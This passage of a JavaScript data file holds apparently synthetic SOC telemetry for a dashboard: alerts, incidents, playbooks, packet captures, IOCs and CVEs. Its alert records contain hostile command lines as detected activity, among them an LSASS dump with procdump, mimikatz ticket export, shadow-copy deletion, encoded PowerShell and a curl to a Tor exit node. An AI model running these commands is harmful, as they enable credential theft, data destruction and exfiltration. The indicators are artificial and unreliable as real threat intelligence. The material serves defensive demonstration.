// ============================================================================
// HJ COMMAND DECK v4.2 PRO — Deterministic Offline SOC Telemetry Dataset
// Zero AI / Zero External API Calls — 100% Local Rules, Correlation & Telemetry
// ============================================================================

window.HJ_DATA = {
  tenants: {
    global: {
      name: "Global Enterprise / Tenant-01",
      openAlerts: 142,
      critical: 18,
      high: 34,
      medium: 90,
      mtta: "2.4 min",
      mttaDelta: "-18.4%",
      mttr: "18.6 min",
      mttrDelta: "-8.2%",
      noiseReduction: "88.4%",
      fpRate: "11.6%",
      sensorHealth: "98.6% (14,204 Connected Agents)",
      ingestEps: "14,820 EPS (1.92 TB/day)",
      storagePct: 74.2,
      hotRetentionDays: 180,
      riskIndex: 2.4
    },
    "prod-us": {
      name: "Prod-US-East-01 (Cloud + EDR)",
      openAlerts: 64,
      critical: 8,
      high: 19,
      medium: 37,
      mtta: "1.9 min",
      mttaDelta: "-21.0%",
      mttr: "14.2 min",
      mttrDelta: "-11.5%",
      noiseReduction: "91.2%",
      fpRate: "8.8%",
      sensorHealth: "99.8% (6,412 Connected Agents)",
      ingestEps: "8,310 EPS (1.08 TB/day)",
      storagePct: 61.5,
      hotRetentionDays: 180,
      riskIndex: 1.9
    },
    "eu-pci": {
      name: "EU-Regulated-PCI (Hybrid On-Prem)",
      openAlerts: 49,
      critical: 6,
      high: 11,
      medium: 32,
      mtta: "2.8 min",
      mttaDelta: "-12.2%",
      mttr: "21.4 min",
      mttrDelta: "-6.4%",
      noiseReduction: "86.1%",
      fpRate: "13.9%",
      sensorHealth: "97.4% (4,980 Connected Agents)",
      ingestEps: "4,420 EPS (0.58 TB/day)",
      storagePct: 82.0,
      hotRetentionDays: 365,
      riskIndex: 2.8
    },
    "ot-plant": {
      name: "OT-ICS-Plant-02 (Agentless + NDR)",
      openAlerts: 29,
      critical: 4,
      high: 4,
      medium: 21,
      mtta: "3.9 min",
      mttaDelta: "-9.0%",
      mttr: "26.5 min",
      mttrDelta: "-4.1%",
      noiseReduction: "81.5%",
      fpRate: "18.5%",
      sensorHealth: "94.1% (2,812 Agents + 418 Agentless OT)",
      ingestEps: "2,090 EPS (0.26 TB/day)",
      storagePct: 68.7,
      hotRetentionDays: 180,
      riskIndex: 3.4
    }
  },

  mitreTactics: [
    { id: "TA0043", short: "Recon", name: "Reconnaissance", cells: [1, 1, 0, 0, 0, 0, 0] },
    { id: "TA0042", short: "Resource Dev", name: "Resource Development", cells: [1, 1, 0, 1, 0, 0, 0] },
    { id: "TA0001", short: "Initial Access", name: "Initial Access", cells: [1, 2, 0, 0, 0, 0, 0] },
    { id: "TA0002", short: "Execution", name: "Execution", cells: [2, 4, 2, 2, 1, 0, 0] },
    { id: "TA0003", short: "Persistence", name: "Persistence", cells: [2, 8, 2, 2, 1, 0, 1] },
    { id: "TA0004", short: "Priv Esc", name: "Privilege Escalation", cells: [1, 1, 0, 0, 0, 0, 0] },
    { id: "TA0005", short: "Def Evasion", name: "Defense Evasion", cells: [3, 5, 3, 2, 1, 1, 0] },
    { id: "TA0006", short: "Cred Access", name: "Credential Access", cells: [1, 3, 2, 2, 1, 0, 0] },
    { id: "TA0007", short: "Discovery", name: "Discovery", cells: [1, 0, 1, 0, 0, 0, 0] },
    { id: "TA0008", short: "Lat Move", name: "Lateral Movement", cells: [1, 2, 1, 1, 1, 0, 0] },
    { id: "TA0010", short: "Exfiltration", name: "Exfiltration", cells: [1, 2, 0, 0, 0, 0, 0] }
  ],

  ingestSeries: {
    labels: ["08:00", "10:00", "12:00", "14:00", "16:00", "18:00", "20:00", "22:00"],
    criticalCampaign: [28, 44, 38, 66, 128, 72, 108, 158],
    phishingBurst: [18, 32, 48, 62, 65, 162, 84, 122],
    baselineIngest: [14, 24, 30, 38, 46, 70, 52, 76]
  },

  alerts: [
    {
      id: "HJ-2026-0842",
      tenant: "global",
      severity: "CRITICAL",
      timestamp: "2026-12-19 15:32:04 UTC",
      timeShort: "15:32:04",
      ruleName: "LSASS Memory Dumping via ProcDump",
      category: "EDR / SIEM",
      sourceEngine: "CrowdStrike Falcon + Splunk ES",
      host: "WS-041.PROD.LAN",
      hostShort: "WS-041",
      user: "NT AUTHORITY\\SYSTEM",
      srcIp: "10.240.12.84",
      dstIp: "10.0.1.5",
      mitreTactic: "Credential Access",
      mitreId: "T1003.001",
      status: "New",
      isolated: false,
      blindSpots: [],
      decisionReason: "",
      ioc: {
        hash: "8f3c91a4d22e7701b89a...0e1a",
        hashVerdict: "Malicious (92/100)",
        ipVerdict: "Internal Pivot -> APT39 TTP Match",
        hostRole: "Finance Workstation (Tier-1 CMDB)",
        userPriv: "SeDebugPrivilege Escalated"
      },
      processTree: [
        { name: "wininit.exe", pid: 612, level: 0, risk: "ok", cmd: "C:\\Windows\\System32\\wininit.exe" },
        { name: "services.exe", pid: 744, level: 1, risk: "ok", cmd: "C:\\Windows\\System32\\services.exe" },
        { name: "lsass.exe", pid: 892, level: 2, risk: "warn", cmd: "Target Process Accessed (PROCESS_VM_READ)" },
        { name: "procdump64.exe", pid: 4412, level: 3, risk: "crit", cmd: "procdump64.exe -ma lsass.exe C:\\temp\\lsass.dmp" },
        { name: "cmd.exe", pid: 4890, level: 4, risk: "high", cmd: "cmd.exe /c powershell -enc SQBFAFgA..." }
      ],
      rawJson: {
        alert_id: "HJ-2026-0842",
        event_id: "4656",
        mitre_id: "T1003.001",
        host: "WS-041.PROD.LAN",
        user: "NT AUTHORITY\\SYSTEM",
        process_name: "procdump64.exe",
        target_process: "lsass.exe",
        command_line: "procdump64.exe -ma lsass.exe C:\\temp\\lsass.dmp",
        privileges_held: "SeDebugPrivilege",
        source_ip: "10.240.12.84",
        severity: "CRITICAL",
        action: "DETECTED_PENDING_CONTAINMENT"
      },
      notes: [
        "L2 Analyst: Initiated memory dump analysis. Escalating to incident response, host isolation recommended."
      ]
    },
    {
      id: "HJ-2026-0841",
      tenant: "global",
      severity: "HIGH",
      timestamp: "2026-12-19 15:28:11 UTC",
      timeShort: "15:28:11",
      ruleName: "Suspicious PowerShell Encoded Command Execution",
      category: "EDR / XDR",
      sourceEngine: "Microsoft Defender XDR + Sentinel",
      host: "SRV-PROD-02",
      hostShort: "SRV-PROD-02",
      user: "adm_j.sharma",
      srcIp: "10.240.14.22",
      dstIp: "198.51.100.42",
      mitreTactic: "Execution",
      mitreId: "T1059.001",
      status: "Triage",
      isolated: false,
      blindSpots: ["Untested Rule"],
      decisionReason: "",
      ioc: {
        hash: "4b71a99f2c18c44e...98f2",
        hashVerdict: "Suspicious Script (74/100)",
        ipVerdict: "C2 Infrastructure (APT-41 Variant)",
        hostRole: "App Server (Crown Jewel Tier-0)",
        userPriv: "Domain Admin Privilege"
      },
      processTree: [
        { name: "explorer.exe", pid: 2104, level: 0, risk: "ok", cmd: "C:\\Windows\\explorer.exe" },
        { name: "cmd.exe", pid: 3328, level: 1, risk: "warn", cmd: "cmd.exe /c start /min" },
        { name: "powershell.exe", pid: 5110, level: 2, risk: "crit", cmd: "powershell.exe -NoP -W Hidden -Enc JABzAD0ATgBlAHcA..." }
      ],
      rawJson: {
        alert_id: "HJ-2026-0841",
        engine: "Sentinel Fusion + Defender XDR",
        mitre_id: "T1059.001",
        host: "SRV-PROD-02",
        user: "adm_j.sharma",
        source_ip: "10.240.14.22",
        dest_ip: "198.51.100.42",
        severity: "HIGH",
        retention_note: "Sentinel hot 90d -> HJ extended 180d"
      },
      notes: [
        "Tier 1: Base64 payload decodes to Invoke-WebRequest stager targeting 198.51.100.42."
      ]
    },
    {
      id: "HJ-2026-0840",
      tenant: "eu-pci",
      severity: "HIGH",
      timestamp: "2026-12-19 15:24:50 UTC",
      timeShort: "15:24:50",
      ruleName: "Potential Lateral Movement / SSH Brute Force + Deception Hit",
      category: "NDR / Deception",
      sourceEngine: "Suricata + Zeek + HJ Honeypot",
      host: "DMZ-FW-01",
      hostShort: "DMZ-FW-01",
      user: "svc_backup",
      srcIp: "10.10.100.45",
      dstIp: "10.0.4.19",
      mitreTactic: "Lateral Movement",
      mitreId: "T1021.004",
      status: "Acknowledged",
      isolated: false,
      blindSpots: ["No EDR Agent", "Stale CMDB"],
      decisionReason: "",
      ioc: {
        hash: "N/A (Network Flow)",
        hashVerdict: "JA4 Fingerprint: t13d1516h2_8daaf6152771",
        ipVerdict: "Internal Honeypot Tripwire Triggered",
        hostRole: "Agentless DMZ Appliance (Stale CMDB)",
        userPriv: "Service Account (SSH Key Reuse)"
      },
      processTree: [
        { name: "sshd[agentless]", pid: 0, level: 0, risk: "warn", cmd: "No EDR Agent on 10.0.4.19 — Telemetry via Zeek/Suricata" },
        { name: "honeypot-ssh-decoy", pid: 2222, level: 1, risk: "crit", cmd: "Canary credential attempted on decoy port 22" }
      ],
      rawJson: {
        alert_id: "HJ-2026-0840",
        sensor: "SecurityOnion-Zeek-02",
        mitre_id: "T1021.004",
        src_ip: "10.10.100.45",
        dst_ip: "10.0.4.19",
        gap_flag: "NO_EDR_AGENT_OT_APPLIANCE",
        deception_hit: true,
        severity: "HIGH"
      },
      notes: [
        "Deception Honeypot confirmed lateral probe from 10.10.100.45 toward unmonitored subnet host 10.0.4.19."
      ]
    },
    {
      id: "HJ-2026-0839",
      tenant: "prod-us",
      severity: "MEDIUM",
      timestamp: "2026-12-19 15:21:18 UTC",
      timeShort: "15:21:18",
      ruleName: "Unusual External Connection to Known Tor Exit Node (TLS 1.3)",
      category: "NDR / TI",
      sourceEngine: "Corelight NDR + OpenCTI MISP",
      host: "USER-LAP-88",
      hostShort: "USER-LAP-88",
      user: "s_patel",
      srcIp: "192.168.42.105",
      dstIp: "185.220.101.34",
      mitreTactic: "Exfiltration",
      mitreId: "T1041",
      status: "Triaged",
      isolated: false,
      blindSpots: ["Encrypted Payload"],
      decisionReason: "",
      ioc: {
        hash: "TLS 1.3 Encrypted (JA3: 773906b0efdefa24...)",
        hashVerdict: "Encrypted Payload — Inspection Blind Spot",
        ipVerdict: "Tor Exit Node (MISP Age: 2d — Active)",
        hostRole: "Remote macOS Endpoint (SentinelOne)",
        userPriv: "Standard User"
      },
      processTree: [
        { name: "launchd", pid: 1, level: 0, risk: "ok", cmd: "/sbin/launchd" },
        { name: "curl", pid: 8814, level: 1, risk: "med", cmd: "curl -s https://185.220.101.34:443/upload.bin" }
      ],
      rawJson: {
        alert_id: "HJ-2026-0839",
        sensor: "Corelight-NDR-01",
        protocol: "TLSv1.3",
        ja3: "773906b0efdefa24a73c33bfe9a697b3",
        payload_visibility: "ENCRYPTED_BLIND_SPOT",
        dst_ip: "185.220.101.34",
        severity: "MEDIUM"
      },
      notes: [
        "Payload unreadable due to TLS 1.3 without SSL proxy; correlated PID via SentinelOne macOS agent."
      ]
    },
    {
      id: "HJ-2026-0838",
      tenant: "ot-plant",
      severity: "CRITICAL",
      timestamp: "2026-12-19 15:08:41 UTC",
      timeShort: "15:08:41",
      ruleName: "Mass File Encryption Activity - Potential Ransomware",
      category: "EDR / SIEM",
      sourceEngine: "SentinelOne Singularity + Google SecOps",
      host: "WS-ENG-411",
      hostShort: "WS-ENG-411",
      user: "r_verma",
      srcIp: "10.240.14.22",
      dstIp: "10.240.20.10",
      mitreTactic: "Defense Evasion",
      mitreId: "T1486",
      status: "New",
      isolated: false,
      blindSpots: [],
      decisionReason: "",
      ioc: {
        hash: "99a01b77c2d01189...44c1",
        hashVerdict: "BlackByte Ransomware Variant (99/100)",
        ipVerdict: "SMB File Share Enumeration",
        hostRole: "Engineering CAD Workstation",
        userPriv: "Local Admin"
      },
      processTree: [
        { name: "services.exe", pid: 700, level: 0, risk: "ok", cmd: "services.exe" },
        { name: "svchost_upd.exe", pid: 6120, level: 1, risk: "crit", cmd: "C:\\ProgramData\\svchost_upd.exe --encrypt-shares" },
        { name: "vssadmin.exe", pid: 6204, level: 2, risk: "crit", cmd: "vssadmin delete shadows /all /quiet" }
      ],
      rawJson: {
        alert_id: "HJ-2026-0838",
        engine: "SentinelOne Storyline (On-Agent Offline Ready)",
        mitre_id: "T1486",
        host: "WS-ENG-411",
        user: "r_verma",
        files_modified_per_sec: 412,
        severity: "CRITICAL"
      },
      notes: [
        "On-agent SentinelOne Storyline triggered even during WAN blip; auto-quarantine pending approval."
      ]
    },
    {
      id: "HJ-2026-0837",
      tenant: "global",
      severity: "HIGH",
      timestamp: "2026-12-19 14:59:18 UTC",
      timeShort: "14:59:18",
      ruleName: "Kerberoasting Ticket Extraction Against DC01-PROD",
      category: "SIEM / EDR",
      sourceEngine: "Elastic Security + Wazuh FIM",
      host: "HR-WS-042",
      hostShort: "HR-WS-042",
      user: "jsmith",
      srcIp: "10.0.4.12",
      dstIp: "10.0.1.5",
      mitreTactic: "Credential Access",
      mitreId: "T1558.003",
      status: "Escalated",
      isolated: false,
      blindSpots: [],
      decisionReason: "",
      ioc: {
        hash: "8f3c91a4d22e7701b89a...0e1a",
        hashVerdict: "Mimikatz / Rubeus Loader (96/100)",
        ipVerdict: "C2 Beacon to 198.51.100.42",
        hostRole: "HR Workstation (Linked to INC-2026-884)",
        userPriv: "Domain Admin / Compromised"
      },
      processTree: [
        { name: "explorer.exe", pid: 1920, level: 0, risk: "ok", cmd: "explorer.exe" },
        { name: "cmd.exe", pid: 2940, level: 1, risk: "warn", cmd: "cmd.exe /c powershell.exe" },
        { name: "powershell.exe", pid: 3110, level: 2, risk: "high", cmd: "powershell.exe -enc <kerberoast>" },
        { name: "mimikatz.exe", pid: 3982, level: 3, risk: "crit", cmd: "mimikatz.exe \"kerberos::list /export\"" }
      ],
      rawJson: {
        alert_id: "HJ-2026-0837",
        incident_id: "INC-2026-884",
        mitre_id: "T1558.003",
        host: "HR-WS-042",
        target_dc: "DC01-PROD",
        user: "jsmith",
        c2_ip: "198.51.100.42",
        severity: "HIGH"
      },
      notes: [
        "Core alert of INC-2026-884 Attack Storyline. C2 beaconing observed at 14:55 UTC."
      ]
    },
    {
      id: "HJ-2026-0836",
      tenant: "global",
      severity: "LOW",
      timestamp: "2026-12-19 14:32:55 UTC",
      timeShort: "14:32:55",
      ruleName: "Excessive Failed Login Attempts (Brute Force)",
      category: "SIEM",
      sourceEngine: "IBM QRadar AQL",
      host: "AUTH-SRV-02",
      hostShort: "AUTH-SRV-02",
      user: "svc_backup",
      srcIp: "10.10.100.45",
      dstIp: "10.10.1.20",
      mitreTactic: "Persistence",
      mitreId: "T1110",
      status: "Triaged",
      isolated: false,
      blindSpots: [],
      decisionReason: "",
      ioc: {
        hash: "N/A",
        hashVerdict: "No binary artifact",
        ipVerdict: "Internal Scanner / Misconfigured Cron",
        hostRole: "Identity Relay Server",
        userPriv: "Service Account"
      },
      processTree: [
        { name: "systemd", pid: 1, level: 0, risk: "ok", cmd: "/lib/systemd/systemd" },
        { name: "sshd", pid: 1442, level: 1, risk: "low", cmd: "Failed password for svc_backup (42 attempts)" }
      ],
      rawJson: {
        alert_id: "HJ-2026-0836",
        engine: "IBM QRadar SIEM",
        aql_eps_peak: 1840,
        host: "AUTH-SRV-02",
        user: "svc_backup",
        severity: "LOW"
      },
      notes: ["Scheduled service key rotation mismatch suspected; verify with Infra team."]
    },
    {
      id: "HJ-2026-0835",
      tenant: "prod-us",
      severity: "INFO",
      timestamp: "2026-12-19 14:15:00 UTC",
      timeShort: "14:15:00",
      ruleName: "Scheduled Task Registered (Sysadmin Maintenance)",
      category: "SIEM / FIM",
      sourceEngine: "Wazuh Agent + OpenSearch",
      host: "WS-HR-04",
      hostShort: "WS-HR-04",
      user: "SYSTEM",
      srcIp: "127.0.0.1",
      dstIp: "127.0.0.1",
      mitreTactic: "Persistence",
      mitreId: "T1053.005",
      status: "Closed",
      isolated: false,
      blindSpots: [],
      decisionReason: "Benign Admin",
      ioc: {
        hash: "Verified Signed Microsoft Binary",
        hashVerdict: "Clean (0/100)",
        ipVerdict: "Loopback",
        hostRole: "HR Endpoint",
        userPriv: "SYSTEM"
      },
      processTree: [
        { name: "services.exe", pid: 604, level: 0, risk: "ok", cmd: "services.exe" },
        { name: "schtasks.exe", pid: 2291, level: 1, risk: "ok", cmd: "schtasks /Create /TN DefenderDailyScan" }
      ],
      rawJson: {
        alert_id: "HJ-2026-0835",
        engine: "Wazuh Open-Source Agent",
        fim_changed: false,
        decision_log: "Benign Admin",
        severity: "INFO"
      },
      notes: ["Closed as Benign Admin — verified IT patch automation schedule."]
    }
  ],

  storylineIncident: {
    id: "INC-2026-884",
    title: "Multi-Stage Credential Extraction & C2 Beaconing",
    cvss: "9.4 CVSS",
    severity: "CRITICAL",
    observables: [
      { type: "Hash", value: "SHA-256: 8f3c...0e1a (Malicious)", status: "Blocked" },
      { type: "IP", value: "198.51.100.42 (C2 Server)", status: "Blocked" },
      { type: "Host", value: "HR-WS-042 (10.0.4.12)", status: "Isolated? Pending" }
    ],
    gaps: [
      { text: "No EDR Agent on Subnet Host 10.0.4.19", level: "red" },
      { text: "Encrypted Payload (TLS 1.3 / No Decryption)", level: "amber" },
      { text: "Stale CMDB Entry (Host unmapped)", level: "amber" }
    ],
    timeline: [
      { time: "14:02", title: "Phishing attachment opened", nodeId: "n_host", detail: "User jsmith opened Invoice_Oct2026.xlsm on HR-WS-042" },
      { time: "14:15", title: "PowerShell payload executed", nodeId: "n_ps", detail: "Encoded script spawned via cmd.exe bypass" },
      { time: "14:28", title: "Credential access attempt", nodeId: "n_mimi", detail: "LSASS handle & Kerberos TGT dump via mimikatz.exe" },
      { time: "14:41", title: "Lateral movement to DC01-PROD", nodeId: "n_dc", detail: "Kerberoasting ticket extraction against 10.0.1.5" },
      { time: "14:55", title: "Active C2 communication", nodeId: "n_c2", detail: "HTTPS beacon every 30s to 198.51.100.42" }
    ]
  },

  cases: [
    {
      id: "INC-2026-884",
      title: "Kerberoasting & Mimikatz C2 Campaign (HR-WS-042 -> DC01-PROD)",
      severity: "CRITICAL",
      stage: "Approval Pending",
      owner: "H. Sharma (L2)",
      slaMinutesLeft: 14,
      observables: ["HR-WS-042", "DC01-PROD", "198.51.100.42", "8f3c...0e1a", "jsmith"],
      playbook: "PB-01: Endpoint Isolate + C2 Sinkhole",
      hypothesis: "Phishing macro led to Mimikatz credential theft; verifying if DC01 krbtgt rotation is required.",
      decisionReason: "",
      timeline: [
        "14:56 UTC — Correlated by HJ Fusion Engine from Elastic + CrowdStrike + Suricata",
        "15:02 UTC — Cortex/TheHive Analyzer enriched 198.51.100.42 (APT-41 C2)",
        "15:10 UTC — Playbook paused at Human Approval Gate for Host Isolation"
      ]
    },
    {
      id: "INC-2026-885",
      title: "LSASS Memory Dump via ProcDump on Finance WS-041",
      severity: "CRITICAL",
      stage: "New",
      owner: "Unassigned",
      slaMinutesLeft: 9,
      observables: ["WS-041.PROD.LAN", "procdump64.exe", "10.240.12.84"],
      playbook: "PB-02: Memory Artifact Dump + Isolate",
      hypothesis: "Check whether IT troubleshooting ticket exists for procdump64.exe.",
      decisionReason: "",
      timeline: [
        "15:32 UTC — Splunk ES + Falcon triggered T1003.001"
      ]
    },
    {
      id: "INC-2026-881",
      title: "Canary SSH Honeypot Tripwire on DMZ Subnet 10.0.4.0/24",
      severity: "HIGH",
      stage: "Triaging",
      owner: "A. Verma (L1)",
      slaMinutesLeft: 42,
      observables: ["10.10.100.45", "10.0.4.19", "svc_backup"],
      playbook: "PB-04: Deception Tripwire Containment",
      hypothesis: "Service account svc_backup may have leaked SSH key or misconfigured Ansible runner.",
      decisionReason: "",
      timeline: [
        "15:24 UTC — Deception SSH decoy logged credential spray",
        "15:27 UTC — Flagged blind spot: 10.0.4.19 has No EDR Agent"
      ]
    },
    {
      id: "INC-2026-879",
      title: "BlackByte Variant Ransomware Containment on HR-SRV04",
      severity: "HIGH",
      stage: "Contained",
      owner: "H. Sharma (L2)",
      slaMinutesLeft: 0,
      observables: ["HR-SRV04", "99a01b77c2d0...44c1"],
      playbook: "PB-03: Ransomware Quarantine + Shadow Copy Verify",
      hypothesis: "Host isolated automatically; forensic disk image in progress.",
      decisionReason: "True Positive",
      timeline: [
        "11:18 UTC — SentinelOne Storyline blocked encryption",
        "11:22 UTC — Host isolated & case moved to Contained"
      ]
    },
    {
      id: "INC-2026-874",
      title: "Scheduled Maintenance Task on WS-HR-04",
      severity: "LOW",
      stage: "Closed",
      owner: "T. Nair (L1)",
      slaMinutesLeft: 0,
      observables: ["WS-HR-04", "schtasks.exe"],
      playbook: "None (Manual Triage)",
      hypothesis: "Verified IT GPO change ticket #CHG-4419.",
      decisionReason: "Benign Admin",
      timeline: [
        "14:15 UTC — Alert raised by Wazuh agent",
        "14:20 UTC — Closed with mandatory Decision Reason: Benign Admin"
      ]
    }
  ],

  playbooks: [
    {
      id: "PB-01",
      name: "C2 Beacon & Lateral Movement Containment",
      engine: "HJ SOAR (XSOAR / TheHive Compatible)",
      schemaHealth: "Healthy (API v4.2 Verified)",
      driftWarning: false,
      runs24h: 14,
      steps: [
        { role: "Trigger", color: "pb-red", title: "High/Crit Lateral Alert", sub: "SIEM + EDR Correlation" },
        { role: "Enrich", color: "pb-blue", title: "Local MISP / OpenCTI", sub: "Hash + IP + Asset Criticality" },
        { role: "Approval Gate", color: "pb-amber", title: "L2 Analyst Confirmation", sub: "Mandatory Check for Tier-0" },
        { role: "Action", color: "pb-green", title: "Isolate Host + Block IP", sub: "EDR + Firewall + Jira Sync" }
      ]
    },
    {
      id: "PB-02",
      name: "Ransomware Kill-Switch & Forensic Snapshot",
      engine: "HJ SOAR + SentinelOne / Falcon",
      schemaHealth: "Healthy (Tested 2h ago)",
      driftWarning: false,
      runs24h: 3,
      steps: [
        { role: "Trigger", color: "pb-red", title: "Mass File Rename / VSS Delete", sub: "On-Agent Storyline" },
        { role: "Enrich", color: "pb-blue", title: "Process Tree + User Session", sub: "Check Signed Binary" },
        { role: "Approval Gate", color: "pb-amber", title: "Auto-Bypass on >200 files/s", sub: "Audit Logged" },
        { role: "Action", color: "pb-green", title: "Kill PID + Isolate + Handover", sub: "Create DFIR Pack" }
      ]
    },
    {
      id: "PB-03",
      name: "Legacy Firewall Webhook Sync (Drift Alert)",
      engine: "ServiceNow / Jira ITSM Connector",
      schemaHealth: "Schema Drift Detected (Field `src_zone` renamed)",
      driftWarning: true,
      runs24h: 29,
      steps: [
        { role: "Trigger", color: "pb-red", title: "SOC Escalated Ticket", sub: "Case Status -> Escalated" },
        { role: "Enrich", color: "pb-blue", title: "Attach IOC & Attack Graph", sub: "Fixes ITSM Enrichment Gap" },
        { role: "Approval Gate", color: "pb-amber", title: "Schema Validation Check", sub: "Warning: Update Payload v3" },
        { role: "Action", color: "pb-green", title: "Sync Ticket & SLA Timer", sub: "Bi-directional Webhook" }
      ]
    }
  ],

  packets: [
    {
      no: 1041,
      time: "14:55:01.104",
      src: "10.0.4.12",
      dst: "198.51.100.42",
      proto: "TLSv1.3",
      len: 517,
      info: "Client Hello (SNI=cdn-telemetry-update.com, JA3=773906b0efdefa24)",
      encryptedBlindSpot: true,
      edrPid: "powershell.exe (PID 3110) — Correlated via EDR",
      tree: [
        "Frame 1041: 517 bytes on wire (4136 bits), interface eth0",
        "Ethernet II, Src: 00:50:56:9a:12:4c, Dst: 00:1b:21:bb:88:01",
        "Internet Protocol Version 4, Src: 10.0.4.12 (HR-WS-042), Dst: 198.51.100.42 (C2)",
        "Transmission Control Protocol, Src Port: 51924, Dst Port: 443, Seq: 1, Ack: 1",
        "Transport Layer Security (TLSv1.3) — [BLIND SPOT: Payload Encrypted; JA3/JA4 Heuristic Match]"
      ],
      hex: [
        "0000   16 03 01 01 d3 01 00 01 cf 03 03 a4 7b 91 c2 08   ............{...",
        "0010   4f 92 11 e8 6a 7c 30 9a 55 1d 2e 8b 44 09 73 21   O...j|0.U...D.s!",
        "0020   00 00 28 13 01 13 02 13 03 c0 2b c0 2f c0 2c c0   ..(.......+./.,.",
        "0030   30 cc a9 cc a8 00 9e 00 9f 01 00 01 5e 00 00 00   0...........^...",
        "0040   1d 00 1b 00 00 18 63 64 6e 2d 74 65 6c 65 6d 65   ......cdn-teleme",
        "0050   74 72 79 2d 75 70 64 61 74 65 2e 63 6f 6d 00 0b   try-update.com.."
      ]
    },
    {
      no: 1042,
      time: "14:55:01.348",
      src: "10.0.4.12",
      dst: "10.0.1.5",
      proto: "KRB5",
      len: 1482,
      info: "TGS-REQ SPN=MSSQLSvc/DC01-PROD.corp:1433 (RC4-HMAC Downgrade)",
      encryptedBlindSpot: false,
      edrPid: "mimikatz.exe (PID 3982) — User: jsmith",
      tree: [
        "Frame 1042: 1482 bytes on wire, Suricata SID: 2034192 (ET Kerberoasting TGS-REQ RC4)",
        "Internet Protocol Version 4, Src: 10.0.4.12, Dst: 10.0.1.5 (DC01-PROD)",
        "Transmission Control Protocol, Src Port: 51930, Dst Port: 88 (Kerberos)",
        "Kerberos V5: TGS-REQ | EncryptionType: rc4-hmac (23) | SPN: MSSQLSvc/DC01-PROD.corp:1433"
      ],
      hex: [
        "0000   6c 82 05 90 30 82 05 8c a1 03 02 01 05 a2 03 02   l...0...........",
        "0010   01 0c a3 82 01 44 30 82 01 40 a0 03 02 01 17 4d   .....D0..@.....M",
        "0020   53 53 51 4c 53 76 63 2f 44 43 30 31 2d 50 52 4f   SSQLSvc/DC01-PRO",
        "0030   44 2e 63 6f 72 70 3a 31 34 33 33 00 1b 00 17 00   D.corp:1433....."
      ]
    },
    {
      no: 1043,
      time: "15:21:18.092",
      src: "192.168.42.105",
      dst: "10.0.0.2",
      proto: "DNS",
      len: 98,
      info: "Standard query A cdn-telemetry-update.com -> 198.51.100.42",
      encryptedBlindSpot: false,
      edrPid: "curl (PID 8814) — User: s_patel",
      tree: [
        "Frame 1043: 98 bytes on wire, Zeek dns.log uid=C9xKpL21",
        "User Datagram Protocol, Src Port: 54012, Dst Port: 53",
        "Domain Name System (query): cdn-telemetry-update.com Type A, Class IN",
        "Threat Intel Match: OpenCTI / MISP APT-41 DGA / Lookalike Domain"
      ],
      hex: [
        "0000   a8 42 01 00 00 01 00 00 00 00 00 00 18 63 64 6e   .B...........cdn",
        "0010   2d 74 65 6c 65 6d 65 74 72 79 2d 75 70 64 61 74   -telemetry-updat",
        "0020   65 2e 63 6f 6d 00 00 01 00 01                     e.com....."
      ]
    },
    {
      no: 1044,
      time: "15:24:50.511",
      src: "10.10.100.45",
      dst: "10.0.4.19",
      proto: "SSHv2",
      len: 214,
      info: "Client: Key Exchange Init -> Agentless Subnet / Deception Probe",
      encryptedBlindSpot: true,
      edrPid: "UNAVAILABLE (No EDR Agent on 10.0.4.19)",
      tree: [
        "Frame 1044: 214 bytes on wire, Security Onion Zeek ssh.log",
        "Internet Protocol Version 4, Src: 10.10.100.45, Dst: 10.0.4.19",
        "SSH Protocol: SSH-2.0-OpenSSH_8.9p1 | Auth Attempts: 42 | Status: DECEPTION_TRIPWIRE"
      ],
      hex: [
        "0000   53 53 48 2d 32 2e 30 2d 4f 70 65 6e 53 53 48 5f   SSH-2.0-OpenSSH_",
        "0010   38 2e 39 70 31 20 55 62 75 6e 74 75 0d 0a         8.9p1 Ubuntu.."
      ]
    }
  ],

  iocs: [
    { indicator: "198.51.100.42", type: "IPv4", actor: "APT-41 Variant", confidence: 96, ageDays: 3, source: "OpenCTI / STIX", mitre: "T1071.001", status: "Active" },
    { indicator: "8f3c91a4d22e7701b89a0019c4e20e1a", type: "SHA-256", actor: "Fin7 / Mimikatz Loader", confidence: 92, ageDays: 5, source: "MISP Feed", mitre: "T1003.001", status: "Active" },
    { indicator: "cdn-telemetry-update.com", type: "Domain", actor: "APT-41 Variant", confidence: 89, ageDays: 4, source: "Mandiant / Local", mitre: "T1566", status: "Active" },
    { indicator: "185.220.101.34", type: "IPv4 (Tor Exit)", actor: "Unknown Exfil", confidence: 78, ageDays: 12, source: "MISP Community", mitre: "T1041", status: "Active" },
    { indicator: "99a01b77c2d01189ab772010ee3144c1", type: "SHA-256", actor: "BlackByte Ransomware", confidence: 99, ageDays: 1, source: "CERT-In Advisory", mitre: "T1486", status: "Active" },
    { indicator: "45.33.32.156", type: "IPv4", actor: "Legacy Scanner", confidence: 34, ageDays: 118, source: "Old CSV Import", mitre: "T1046", status: "Stale (Decay Candidate)" },
    { indicator: "old-c2-2024.example.net", type: "Domain", actor: "Retired Phish Kit", confidence: 22, ageDays: 210, source: "MISP Archive", mitre: "T1566", status: "Stale (Decay Candidate)" }
  ],

  vulnerabilities: [
    { cve: "CVE-2026-21809", title: "Windows Kerberos PAC Validation Elevation of Privilege", cvss: 9.8, asset: "DC01-PROD", scanner: "Tenable Nessus", patchAgeDays: 4, blindSpot: "None (Credentialed Scan)", remediation: "Apply KB5048112 immediately" },
    { cve: "CVE-2026-19402", title: "OpenSSL TLS 1.3 Buffer Overread in Legacy Gateway", cvss: 8.6, asset: "DMZ-FW-01", scanner: "Qualys VMDR", patchAgeDays: 19, blindSpot: "No EDR Agent", remediation: "Upgrade appliance firmware 11.4.2" },
    { cve: "CVE-2025-44110", title: "Apache Log4j / Spring Expression Injection", cvss: 9.1, asset: "SRV-PROD-02", scanner: "OpenVAS", patchAgeDays: 11, blindSpot: "Ephemeral Container Drift", remediation: "Rebuild container image v2.4.9" },
    { cve: "CVE-2026-08814", title: "Microsoft Office Macro Sandbox Escape (0-Day Patched)", cvss: 7.8, asset: "HR-WS-042", scanner: "Defender TVM", patchAgeDays: 2, blindSpot: "Disconnected Laptop Window", remediation: "Block unsigned VBA via GPO" }
  ],

  assets: [
    { hostname: "DC01-PROD", ip: "10.0.1.5", os: "Windows Server 2022", criticality: "Tier-0 (Crown Jewel)", edr: "CrowdStrike Falcon", cmdb: "Synced (2h ago)", retention: "180d Hot", gaps: [] },
